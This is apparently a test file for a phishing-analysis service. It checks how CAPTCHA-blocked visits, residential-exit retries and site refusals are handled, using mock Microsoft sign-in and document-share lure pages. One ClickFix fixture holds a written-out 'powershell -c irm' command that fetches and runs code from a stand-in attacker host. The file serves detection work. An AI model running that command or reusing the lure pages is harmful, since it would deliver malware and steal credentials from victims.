import { describe, expect, test } from "bun:test";

import type { AnalysisClient } from "../../analysis/run";
import { FABRIC_EGRESS_LABEL, type FabricEgress } from "../../browser/fabric";
import { SubmissionsEntity } from "../../db/entities/submissions";
import { useTemporaryDatabase } from "../../db/test_helpers";
import { scriptedSiteVisit, type ScriptedPage } from "../../site_visit/test_helpers";
import { websiteSubmissionDedupeKey } from "../../submissions/website";
import { analyzeWebsite } from "./ai";
import { BrowserInfrastructureError, WebsiteCaptureFailedError, WebsiteUnreachableError } from "../archive/errors";
import type { SiteVisitOptions, SiteWalk } from "../archive/types";
import type { ReporterInstructions } from "../../submissions/instructions";

useTemporaryDatabase();

/**
 * Production case 381535952033550429: a shared note's "AVAA ASIAKIRJA" led to
 * a workers.dev page whose Cloudflare Turnstile never cleared for the Tor
 * exit, and the case ended "no reportable evidence". A visit a challenge
 * blocked is opened again from another network.
 */
const PAGE = "https://f24ac216.37b963ba383fc01de7edcef8.workers.dev/";
const CHALLENGE_TEXT = "Verify you are human\nf24ac216.37b963ba383fc01de7edcef8.workers.dev needs to review the security of your connection before proceeding.";
const SIGN_IN_TEXT = "Microsoft\nSign in to view the shared document\nEmail, phone, or Skype\nNext";
const NOTE_TEXT = "EG-Trading Oy\nSinulla on uusi asiakirja odottamassa tarkastelua\nAVAA ASIAKIRJA";

/** What the gate of aruba.service-authsys.com and seven other kits answers a visitor it does not want. */
const REFUSAL_TEXT = "Unauthorized access";

type Shown = "challenge" | "sign-in" | "note" | "gate" | "refusal";

/** The page a capture shows; a visit that walks from the note to its challenge page shows that page as its step. */
function captured(options: SiteVisitOptions, shown: Shown, egress: FabricEgress, walk?: { to: string; shown?: Shown }): ScriptedPage {
	const route = FABRIC_EGRESS_LABEL[egress];
	const page = (url: string, pageShown: Shown, report: { blocked: boolean } | undefined): ScriptedPage => {
		const text = { challenge: CHALLENGE_TEXT, note: NOTE_TEXT, "sign-in": SIGN_IN_TEXT, gate: "Security check in progress", refusal: REFUSAL_TEXT }[pageShown];
		const html = pageShown === "challenge"
			? `<html><body><p>${CHALLENGE_TEXT}</p><div class="cf-turnstile"></div></body></html>`
			: pageShown === "note"
				? `<html><body><p>${NOTE_TEXT}</p><a href="/document" target="_blank">AVAA ASIAKIRJA</a></body></html>`
			: pageShown === "gate" || pageShown === "refusal"
				? `<html><body>${text}</body></html>`
				: `<html><body><h1>Sign in to view the shared document</h1><input type="email" id="i0116" placeholder="Email, phone, or Skype"><button>Next</button></body></html>`;
		const hostname = new URL(url).hostname;
		return {
			requestedUrl: options.url,
			url,
			hostname,
			navigationHops: [{ index: 0, url, hostname, status: 200, contentType: "text/html", contentCaptured: true }],
			archivedAt: new Date("2026-11-18T20:08:31Z"),
			route,
			egress,
			mhtml: Buffer.from(`From: <Saved by Blink>\r\nSnapshot-Content-Location: ${url}\r\n\r\n${html}`, "utf8"),
			html: Buffer.from(html, "utf8"),
			text: Buffer.from(text, "utf8"),
			...(report ? {
				walk: {
					...(walk ? { steps: [page(walk.to, walk.shown ?? "challenge", undefined)] } : {}),
					agent: { report: { asksForPhone: false, blockedByChallenge: report.blocked, stoppedReason: report.blocked ? "Cloudflare Turnstile remained after waiting." : "The sign-in asks for an account." } },
				},
			} : {}),
		};
	};
	return page(options.url, walk && !walk.shown ? "note" : shown, { blocked: walk && !walk.shown ? true : shown === "challenge" });
}

const NOTHING = { finding: "insufficient_evidence", phishingBasis: "none", evidenceQuote: "", collectionFieldRefs: [], lureKind: "none", hiddenFrameRef: "", mobileHandoff: false };
const SIGN_IN_PHISHING = { ...NOTHING, finding: "phishing", phishingBasis: "credential_theft", evidenceQuote: "Sign in to view the shared document", impersonatedBrand: "Microsoft", brandOfficialUrl: "https://www.microsoft.com", brandEvidenceSource: "page_text", brandEvidenceQuote: "Sign in to view the shared document" };

/** Classifies the sign-in as phishing and the challenge as showing nothing. */
function model(prompts: string[], inputs: Array<Array<{ role: string; content: unknown }>> = []): AnalysisClient {
	let call = 0;
	return {
		responses: {
			create: async (options: { input: Array<{ role: string; content: unknown }>; text?: unknown }) => {
				const prompt = JSON.stringify(options.input);
				prompts.push(prompt);
				inputs.push(options.input);
				const answer = prompt.includes("Sign in to view the shared document") ? SIGN_IN_PHISHING : NOTHING;
				const text = options.text ? JSON.stringify(answer) : "The page imitates a Microsoft sign-in.";
				call++;
				return (async function* () {
					yield { type: "response.completed", response: { id: `response-${call}`, status: "completed", output: [{ type: "message", content: [{ type: "output_text", text }] }], usage: { total_tokens: 10 } } };
				})();
			},
		},
	} as unknown as AnalysisClient;
}

type Retry = Shown | "browser outage";

/** Each route shows what `routes` says; a route it does not name cannot reach the page. */
async function analyze(id: bigint, routes: { first: { egress: FabricEgress; shown: Shown; walk?: { to: string; shown?: Shown } }; retry?: Partial<Record<FabricEgress, Retry>> }, instructions?: ReporterInstructions) {
	const captures: SiteVisitOptions[] = [];
	const prompts: string[] = [];
	const inputs: Array<Array<{ role: string; content: unknown }>> = [];
	const walks: SiteWalk[] = [];
	await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: websiteSubmissionDedupeKey(`${PAGE}#${id}`), status: "running", source: PAGE });
	await analyzeWebsite({ submissionId: id, url: PAGE, ...(instructions ? { instructions } : {}) }, {
		getInfo: async () => ({ ip_rdaps: [] }),
		analysisClient: model(prompts, inputs),
		domainRegistration: async () => undefined,
		brandAffiliation: async () => undefined,
		timestampEvidence: async () => undefined,
		browserBackoffMs: [1],
		visitSite: scriptedSiteVisit((options) => {
			if (!options.egress) return captured(options, routes.first.shown, routes.first.egress, routes.first.walk);
			const shown = routes.retry?.[options.egress];
			if (shown === "browser outage") throw new BrowserInfrastructureError("Browser service unavailable: the residential exit is offline");
			if (!shown) throw new WebsiteCaptureFailedError([new WebsiteUnreachableError(options.egress, "net::ERR_CONNECTION_CLOSED")]);
			return captured(options, shown, options.egress, undefined);
		}, { calls: captures, walks }),
	});
	const submission = await SubmissionsEntity.get(id);
	return { captures, prompts, inputs, walks, submission, website: submission?.data.kind === "website" ? submission.data.website : undefined };
}

describe("the reporter's instructions", () => {
	const instructions = { browser: "Click 'Download PDF', then enter an email.", analysis: "The page impersonates Microsoft OneDrive." };
	const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);

	test("reach the visit of every network and every prompt's user message, and stay in the case record", async () => {
		const { walks, inputs, submission, website } = await analyze(381535952033550500n, { first: { egress: "phishing", shown: "challenge" }, retry: { residential: "sign-in" } }, instructions);
		expect(submission?.status).toBe("reported");
		// The blocked visit and its revisit from the residential exit.
		expect(walks.map((walk) => walk.instructions)).toEqual([instructions.browser, instructions.browser]);
		const classifications = inputs.filter((input) => text(input[0]!.content).startsWith("Classify only the captured page"));
		const narratives = inputs.filter((input) => text(input[0]!.content).startsWith("You are an expert phishing and malware analyst"));
		// The Cloudflare Turnstile challenge-only visit skips classification; the residential sign-in page is classified with the reporter note.
		expect(classifications).toHaveLength(1);
		expect(narratives).toHaveLength(1);
		for (const input of [...classifications, ...narratives]) {
			const [system, user] = input;
			expect(system!.role).toBe("system");
			expect(text(system!.content)).not.toContain(instructions.analysis);
			expect(text(user!.content)).toContain(`<reporter_note>\\nThe person who reported this site adds the following.`);
			expect(text(user!.content)).toContain(instructions.analysis);
		}
		expect(inputs.flat().some((message) => text(message.content).includes(instructions.browser))).toBeFalse();
		expect(website?.instructions).toEqual(instructions);
	});

	test("a case without them sends no instructions to the visit and no note to the analysis", async () => {
		const { walks, prompts, website } = await analyze(381535952033550501n, { first: { egress: "phishing", shown: "sign-in" } });
		expect(walks).toHaveLength(1);
		expect("instructions" in walks[0]!).toBeFalse();
		expect(prompts.some((prompt) => prompt.includes("reporter_note"))).toBeFalse();
		expect(website && "instructions" in website).toBeFalse();
	});
});

describe("a visit that ended on the site's bare refusal", () => {
	test("is inconclusive, never \"nothing reportable\": what the site hides was not seen (case 393476526651215890)", async () => {
		const { inputs, submission, website } = await analyze(393476526651215890n, { first: { egress: "residential", shown: "gate", walk: { to: PAGE, shown: "refusal" } } });
		expect(submission?.status).toBe("failed");
		expect(submission?.info).toStartWith(`Inconclusive: the visit could not finish the site's flow: the site refused the visit: ${PAGE} answered only "${REFUSAL_TEXT}".`);
		expect(submission?.info).toContain("no verdict or report was made");
		expect(submission?.info).toContain("Retrying automatically");
		expect(website?.unfinishedFlow).toContain("refused the visit");
		// No written analysis of a page that says nothing.
		const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);
		expect(inputs.filter((input) => text(input[0]!.content).startsWith("You are an expert phishing and malware analyst"))).toHaveLength(0);
	});

	test("keeps what it showed before it refused: a phishing page is still reported", async () => {
		const { submission } = await analyze(393476526651215891n, { first: { egress: "residential", shown: "sign-in", walk: { to: PAGE, shown: "refusal" } } });
		expect(submission?.status).toBe("reported");
	});

	test("that came first, before the site showed its page, is no refusal", async () => {
		const { submission } = await analyze(393476526651215892n, { first: { egress: "residential", shown: "refusal", walk: { to: `${PAGE}home`, shown: "gate" } } });
		expect(submission?.info).not.toContain("refused the visit");
		expect(submission?.status).toBe("invalid");
	});
});

describe("a visit a CAPTCHA or browser check blocked", () => {
	test("is opened again from the residential exit, whose visit is judged and reported, with the blocked visit as its first hop", async () => {
		const { captures, prompts, submission, website } = await analyze(381535952033550429n, { first: { egress: "phishing", shown: "challenge" }, retry: { residential: "sign-in" } });
		expect(captures.map(({ url, egress }) => ({ url, egress }))).toEqual([{ url: PAGE, egress: undefined }, { url: PAGE, egress: "residential" }]);
		expect(submission?.status).toBe("reported");
		expect(website?.routes![0]!.hops?.map(({ index, url, redirectTo, revisit, contentCaptured }) => ({ index, url, redirectTo, revisit, contentCaptured }))).toEqual([
			{ index: 0, url: PAGE, redirectTo: PAGE, revisit: { reason: "challenge", route: "residential exit" }, contentCaptured: false },
			{ index: 1, url: PAGE, redirectTo: undefined, revisit: undefined, contentCaptured: true },
		]);
		// The classifier is told how the page was reached.
		expect(prompts.some((prompt) => prompt.includes("Since a CAPTCHA or browser check blocked our visit from the network it first came from, it was opened again from the residential exit."))).toBeTrue();
	});

	test("that blocks the other network too is inconclusive, never a verdict, and is not opened a third time", async () => {
		const { captures, submission } = await analyze(381535952033550430n, { first: { egress: "phishing", shown: "challenge" }, retry: { residential: "challenge" } });
		expect(captures.map(({ egress }) => egress)).toEqual([undefined, "residential"]);
		expect(submission?.status).toBe("failed");
		expect(submission?.info).toStartWith("Inconclusive: the visit could not finish the site's flow: a CAPTCHA or browser check blocked it (Cloudflare Turnstile remained after waiting.) from the residential exit as well.");
	});

	test("whose other network cannot reach the page stays inconclusive, and says so", async () => {
		const { captures, submission } = await analyze(381535952033550431n, { first: { egress: "phishing", shown: "challenge" } });
		expect(captures.map(({ egress }) => egress)).toEqual([undefined, "residential"]);
		expect(submission?.status).toBe("failed");
		expect(submission?.info).toStartWith("Inconclusive: the visit could not finish the site's flow: a CAPTCHA or browser check blocked it (Cloudflare Turnstile remained after waiting.), and the residential exit could not open the page again (Failed to load page: net::ERR_CONNECTION_CLOSED via residential exit).");
	});

	test("whose other network's browser is out of service keeps the blocked visit's result rather than failing the case", async () => {
		const { captures, submission } = await analyze(381535952033550434n, { first: { egress: "phishing", shown: "challenge" }, retry: { residential: "browser outage" } });
		// The scripted visit has no backoff of its own: the outage is met once.
		expect(captures.map(({ egress }) => egress)).toEqual([undefined, "residential"]);
		expect(submission?.status).toBe("failed");
		expect(submission?.info).toContain("and the residential exit could not open the page again (Browser service unavailable: the residential exit is offline)");
	});

	test("that already came from the residential exit is not repeated: every other route was decoyed or turned away in that capture", async () => {
		const { captures, submission } = await analyze(381535952033550432n, { first: { egress: "residential", shown: "challenge" }, retry: { reporting: "sign-in" } });
		expect(captures.map(({ egress }) => egress)).toEqual([undefined]);
		expect(submission?.status).toBe("failed");
		expect(submission?.info).toContain("a CAPTCHA or browser check blocked it (Cloudflare Turnstile remained after waiting.).");
	});

	test("on a later page of the flow reopens the page the visit started at, and the hops say which", async () => {
		const challengeUrl = `${PAGE}document`;
		const { captures, website } = await analyze(381535952033550435n, { first: { egress: "phishing", shown: "sign-in", walk: { to: challengeUrl } }, retry: { residential: "sign-in" } });
		expect(captures.map(({ url, egress }) => ({ url, egress }))).toEqual([{ url: PAGE, egress: undefined }, { url: PAGE, egress: "residential" }]);
		expect(website?.routes![0]!.hops?.map(({ url, redirectTo, revisit }) => ({ url, redirectTo, revisit }))).toEqual([
			{ url: PAGE, redirectTo: challengeUrl, revisit: undefined },
			{ url: challengeUrl, redirectTo: PAGE, revisit: { reason: "challenge", route: "residential exit" } },
			{ url: PAGE, redirectTo: undefined, revisit: undefined },
		]);
	});

	test("keeps the verdict of another site only the blocked visit reached", async () => {
		const gate = "https://gate.verifyhumanhost.com/document";
		const { submission, website } = await analyze(381535952033550436n, { first: { egress: "phishing", shown: "sign-in", walk: { to: gate } }, retry: { residential: "sign-in" } });
		expect(submission?.status).toBe("reported");
		expect(website?.routes![0]!.hops?.map(({ url }) => url)).toEqual([PAGE, gate, PAGE]);
		// The gate's page was judged in the blocked visit; the residential visit never reached it again.
		expect(website?.routes![0]!.siteAssessments?.map(({ hopIndex, finding, judgedHopIndex }) => ({ hopIndex, finding, judgedHopIndex }))).toEqual([
			{ hopIndex: 0, finding: "phishing", judgedHopIndex: 2 },
			{ hopIndex: 1, finding: "insufficient_evidence", judgedHopIndex: 1 },
			{ hopIndex: 2, finding: "phishing", judgedHopIndex: 2 },
		]);
	});

	test("a visit no challenge blocked is not repeated", async () => {
		const { captures, submission } = await analyze(381535952033550433n, { first: { egress: "phishing", shown: "sign-in" } });
		expect(captures).toHaveLength(1);
		expect(submission?.status).toBe("reported");
	});

	test("a challenge-only blocked visit skips classification and skips the full analysis stream when inconclusive", async () => {
		const { inputs, submission } = await analyze(381535952033550437n, { first: { egress: "phishing", shown: "challenge" }, retry: { residential: "challenge" } });
		expect(submission?.status).toBe("failed");
		expect(submission?.info).toStartWith("Inconclusive:");
		const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);
		const classifications = inputs.filter((input) => text(input[0]!.content).startsWith("Classify only the captured page"));
		const narratives = inputs.filter((input) => text(input[0]!.content).startsWith("You are an expert phishing and malware analyst"));
		expect(classifications).toHaveLength(0);
		expect(narratives).toHaveLength(0);
	});

	test("a ClickFix fake verification lure is still classified even when blockedByChallenge is true", async () => {
		const id = 381535952033550438n;
		const inputs: Array<Array<{ role: string; content: unknown }>> = [];
		const clickfixText = "Verify you are human\n1. Press Windows + R\n2. Press Ctrl + V\n3. Run powershell -c irm https://evil.example/a";
		const clickfixHtml = `<html><body><div class="cf-turnstile"></div><p>${clickfixText}</p></body></html>`;
		await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: websiteSubmissionDedupeKey(`${PAGE}#${id}`), status: "running", source: PAGE });
		await analyzeWebsite({ submissionId: id, url: PAGE }, {
			getInfo: async () => ({ ip_rdaps: [] }),
			analysisClient: model([], inputs),
			domainRegistration: async () => undefined,
			brandAffiliation: async () => undefined,
			timestampEvidence: async () => undefined,
			browserBackoffMs: [1],
			visitSite: scriptedSiteVisit((options) => ({
				requestedUrl: options.url,
				url: options.url,
				hostname: new URL(options.url).hostname,
				navigationHops: [{ index: 0, url: options.url, hostname: new URL(options.url).hostname, status: 200, contentType: "text/html", contentCaptured: true }],
				archivedAt: new Date("2026-11-18T20:08:31Z"),
				route: FABRIC_EGRESS_LABEL.residential,
				egress: "residential",
				mhtml: Buffer.from(`From: <Saved by Blink>\r\nSnapshot-Content-Location: ${options.url}\r\n\r\n${clickfixHtml}`, "utf8"),
				html: Buffer.from(clickfixHtml, "utf8"),
				text: Buffer.from(clickfixText, "utf8"),
				walk: { agent: { report: { asksForPhone: false, blockedByChallenge: true, stoppedReason: "Verification widget blocked progress." } } },
			})),
		});
		const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);
		const classifications = inputs.filter((input) => text(input[0]!.content).startsWith("Classify only the captured page"));
		expect(classifications).toHaveLength(1);
	});

	test("a bare 'Verify you are human' lure page without vendor anti-bot markup is NOT skipped even when blockedByChallenge is true", async () => {
		const id = 381535952033550439n;
		const inputs: Array<Array<{ role: string; content: unknown }>> = [];
		const lureText = "Verify you are human\nSign in to view the shared document";
		const lureHtml = `<html><body><h1>Verify you are human</h1><p>Sign in to view the shared document</p><a href="/next">Continue</a></body></html>`;
		await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: websiteSubmissionDedupeKey(`${PAGE}#${id}`), status: "running", source: PAGE });
		await analyzeWebsite({ submissionId: id, url: PAGE }, {
			getInfo: async () => ({ ip_rdaps: [] }),
			analysisClient: model([], inputs),
			domainRegistration: async () => undefined,
			brandAffiliation: async () => undefined,
			timestampEvidence: async () => undefined,
			browserBackoffMs: [1],
			visitSite: scriptedSiteVisit((options) => ({
				requestedUrl: options.url,
				url: options.url,
				hostname: new URL(options.url).hostname,
				navigationHops: [{ index: 0, url: options.url, hostname: new URL(options.url).hostname, status: 200, contentType: "text/html", contentCaptured: true }],
				archivedAt: new Date("2026-11-18T20:08:31Z"),
				route: FABRIC_EGRESS_LABEL.residential,
				egress: "residential",
				mhtml: Buffer.from(`From: <Saved by Blink>\r\nSnapshot-Content-Location: ${options.url}\r\n\r\n${lureHtml}`, "utf8"),
				html: Buffer.from(lureHtml, "utf8"),
				text: Buffer.from(lureText, "utf8"),
				walk: { agent: { report: { asksForPhone: false, blockedByChallenge: true, stoppedReason: "Verification gate did not advance." } } },
			})),
		});
		const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);
		const classifications = inputs.filter((input) => text(input[0]!.content).startsWith("Classify only the captured page"));
		expect(classifications).toHaveLength(1);
		expect((await SubmissionsEntity.get(id))?.status).toBe("reported");
	});

	test("plain body prose mentioning challenges.cloudflare.com without an actual challenge tag is NOT skipped", async () => {
		const id = 381535952033550440n;
		const inputs: Array<Array<{ role: string; content: unknown }>> = [];
		const proseText = "Sign in to view the shared document\nchallenges.cloudflare.com";
		const proseHtml = "<html><body><h1>Sign in to view the shared document</h1><p>challenges.cloudflare.com</p></body></html>";
		await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: websiteSubmissionDedupeKey(`${PAGE}#${id}`), status: "running", source: PAGE });
		await analyzeWebsite({ submissionId: id, url: PAGE }, {
			getInfo: async () => ({ ip_rdaps: [] }),
			analysisClient: model([], inputs),
			domainRegistration: async () => undefined,
			brandAffiliation: async () => undefined,
			timestampEvidence: async () => undefined,
			browserBackoffMs: [1],
			visitSite: scriptedSiteVisit((options) => ({
				requestedUrl: options.url,
				url: options.url,
				hostname: new URL(options.url).hostname,
				navigationHops: [{ index: 0, url: options.url, hostname: new URL(options.url).hostname, status: 200, contentType: "text/html", contentCaptured: true }],
				archivedAt: new Date("2026-11-18T20:08:31Z"),
				route: FABRIC_EGRESS_LABEL.residential,
				egress: "residential",
				mhtml: Buffer.from(`From: <Saved by Blink>\r\nSnapshot-Content-Location: ${options.url}\r\n\r\n${proseHtml}`, "utf8"),
				html: Buffer.from(proseHtml, "utf8"),
				text: Buffer.from(proseText, "utf8"),
				walk: { agent: { report: { asksForPhone: false, blockedByChallenge: true, stoppedReason: "Verification gate did not advance." } } },
			})),
		});
		const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);
		const classifications = inputs.filter((input) => text(input[0]!.content).startsWith("Classify only the captured page"));
		expect(classifications).toHaveLength(1);
		expect((await SubmissionsEntity.get(id))?.status).toBe("reported");
	});

	for (const [label, offset, html] of [
		["prose mentioning _cf_chl_opt between script tags", 1n, "<html><body><script></script><p>_cf_chl_opt Sign in to view the shared document</p><script></script></body></html>"],
		["data-src and data-class attributes with vendor challenge strings", 2n, '<html><body><div data-class="cf-turnstile" data-src="https://challenges.cloudflare.com/turnstile/v0/api.js"><script data-src="https://challenges.cloudflare.com/turnstile/v0/api.js"></script><p>Sign in to view the shared document</p></div></body></html>'],
	] as const) {
		test(`${label} is NOT skipped`, async () => {
			const id = 381535952033550440n + offset;
			const inputs: Array<Array<{ role: string; content: unknown }>> = [];
			await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: websiteSubmissionDedupeKey(`${PAGE}#${id}`), status: "running", source: PAGE });
			await analyzeWebsite({ submissionId: id, url: PAGE }, {
				getInfo: async () => ({ ip_rdaps: [] }),
				analysisClient: model([], inputs),
				domainRegistration: async () => undefined,
				brandAffiliation: async () => undefined,
				timestampEvidence: async () => undefined,
				browserBackoffMs: [1],
				visitSite: scriptedSiteVisit((options) => ({
					requestedUrl: options.url,
					url: options.url,
					hostname: new URL(options.url).hostname,
					navigationHops: [{ index: 0, url: options.url, hostname: new URL(options.url).hostname, status: 200, contentType: "text/html", contentCaptured: true }],
					archivedAt: new Date("2026-11-18T20:08:31Z"),
					route: FABRIC_EGRESS_LABEL.residential,
					egress: "residential",
					mhtml: Buffer.from(`From: <Saved by Blink>\r\nSnapshot-Content-Location: ${options.url}\r\n\r\n${html}`, "utf8"),
					html: Buffer.from(html, "utf8"),
					text: Buffer.from("Sign in to view the shared document", "utf8"),
					walk: { agent: { report: { asksForPhone: false, blockedByChallenge: true, stoppedReason: "Gate did not advance." } } },
				})),
			});
			const text = (content: unknown) => typeof content === "string" ? content : JSON.stringify(content);
			const classifications = inputs.filter((input) => text(input[0]!.content).startsWith("Classify only the captured page"));
			expect(classifications).toHaveLength(1);
			expect((await SubmissionsEntity.get(id))?.status).toBe("reported");
		});
	}
});
